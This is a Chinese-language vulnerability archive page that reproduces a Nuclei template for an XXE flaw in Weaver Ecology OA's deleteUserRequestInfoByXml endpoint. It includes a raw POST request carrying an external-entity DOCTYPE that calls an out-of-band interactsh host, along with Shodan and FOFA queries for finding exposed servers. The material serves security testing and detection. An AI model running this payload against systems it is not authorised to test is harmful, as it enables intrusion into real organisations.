---
title: 'ecology-oa-byxml-xxe: EcologyOA deleteUserRequestInfoByXml - XML External Entity Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ecology-oa-byxml-xxe
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-oa-byxml-xxe.yaml
biupoc_url: https://poc.biu.life/ti/k8HVnxUC1mJKCwos-En95rU1UpRG1NoeKQM4eaW6IJx8P4UM-A-XebFaDOR7kGPSv3Dpu3EPr1tAVPcM0at1x27aHpMlVQRhdBrlnOupwGk_jwOw_3afl8vWzkjt2etaHvjGEmtzFaj-ySHM
references:
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-deleteUserRequestInfoByXml-xxe.yaml
- https://github.com/Secur1ty0/Xray-pocs/blob/main/ecology-deleteuserrequestinfobyxml-xxe.yml
- https://cn-sec.com/archives/3005370.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# ecology-oa-byxml-xxe: EcologyOA deleteUserRequestInfoByXml - XML External Entity Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k8HVnxUC1mJKCwos-En95rU1UpRG1NoeKQM4eaW6IJx8P4UM-A-XebFaDOR7kGPSv3Dpu3EPr1tAVPcM0at1x27aHpMlVQRhdBrlnOupwGk_jwOw_3afl8vWzkjt2etaHvjGEmtzFaj-ySHM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ecology-oa-byxml-xxe
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EcologyOA deleteUserRequestInfoByXml interface has XXE

## PoC

```yaml
id: ecology-oa-byxml-xxe

info:
  name: EcologyOA deleteUserRequestInfoByXml - XML External Entity Injection
  author: SleepingBag945
  severity: high
  description: |
    EcologyOA deleteUserRequestInfoByXml interface has XXE
  classification:
    cwe-id: CWE-611,CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
  tags: ecology-oa,xxe,vuln

http:
  - raw:
      - |
        POST /rest/ofs/deleteUserRequestInfoByXml HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/xml
        Accept-Encoding: gzip

        <?xml version="1.0" encoding="utf-8"?>
        <!DOCTYPE syscode SYSTEM "http://{{interactsh-url}}">
        <M><syscode>&send;</syscode></M>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'WfData'

      - type: word
        part: header
        words:
          - 'application/xml'

      - type: word
        part: interactsh_protocol
        words:
          - "dns"
# digest: 4a0a00473045022100c84427b6b8d181a177e349cf829f67df5954468df7b251f981f9273a001fab0a0220261a41b841bab4b26109c55dceb1b5f952804c121bdd671b9bf1891265e1c043:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-oa-byxml-xxe-ecologyoa-deleteuserrequestinfobyxml-xml-external-entity-injection.yaml`](../../pocs/2025/2025_ecology-oa-byxml-xxe-ecologyoa-deleteuserrequestinfobyxml-xml-external-entity-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-oa-byxml-xxe.yaml
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-deleteUserRequestInfoByXml-xxe.yaml
- https://github.com/Secur1ty0/Xray-pocs/blob/main/ecology-deleteuserrequestinfobyxml-xxe.yml
- https://cn-sec.com/archives/3005370.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
